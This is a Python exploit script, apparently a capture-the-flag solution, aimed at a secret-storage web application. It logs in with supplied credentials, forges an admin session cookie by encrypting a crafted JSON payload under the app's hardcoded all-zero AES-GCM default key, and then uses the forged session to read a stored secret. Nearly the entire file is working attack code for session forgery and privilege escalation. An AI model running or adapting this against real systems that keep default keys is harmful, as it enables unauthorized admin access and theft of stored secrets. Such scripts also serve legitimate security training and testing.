#!/usr/bin/env python3
import argparse
import base64
import os

import requests
from cryptography.hazmat.primitives.ciphers.aead import AESGCM


COOKIE = "secret_storage_session"
AAD = b"secret/session/v1"
ZERO_KEY = b"\x00" * 32  # Config's public default: base64("0x00" * 32)


def forge_admin_cookie(user_id=1):
    nonce = os.urandom(12)
    payload = b'{"user_id":%d,"role":"admin"}' % user_id
    encrypted = AESGCM(ZERO_KEY).encrypt(nonce, payload, AAD)
    return base64.urlsafe_b64encode(nonce + encrypted).decode()


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("base_url", help="instance URL, e.g. https://host:1337")
    parser.add_argument("--user-id", type=int, default=1)
    parser.add_argument("--insecure", action="store_true", help="disable TLS verification")
    args = parser.parse_args()

    base = args.base_url.rstrip("/")
    http = requests.Session()
    verify = not args.insecure

    login = http.post(
        base + "/api/v1/auth/login",
        json={
            "email": "maya.chen@brunnercorp.tld",
            "password": "Odense2026!",
        },
        timeout=10,
        verify=verify,
    )
    print("login:", login.status_code, login.text)

    # The application trusts an encrypted session whose key is the hardcoded
    # all-zero default.  User id 1 is the admin/Flag owner in the export.
    # Remove the domain-scoped cookie issued by login.  Adding a second cookie
    # with the same name can leave both in the Cookie header, and the server
    # may then parse the original Maya session instead of the forged one.
    http.cookies.clear()
    http.cookies.set(COOKIE, forge_admin_cookie(args.user_id), path="/")

    me = http.get(base + "/api/v1/me", timeout=10, verify=verify)
    print("forged session:", me.status_code, me.text)
    if me.status_code != 200:
        raise SystemExit("session forgery rejected; instance may override SECRET_STORAGE_KEY")

    flag = http.get(base + "/api/v1/secrets/5", timeout=10, verify=verify)
    print("secret 5:", flag.status_code, flag.text)
    if flag.ok:
        body = flag.json()
        if isinstance(body.get("value"), str):
            print(body["value"])


if __name__ == "__main__":
    main()
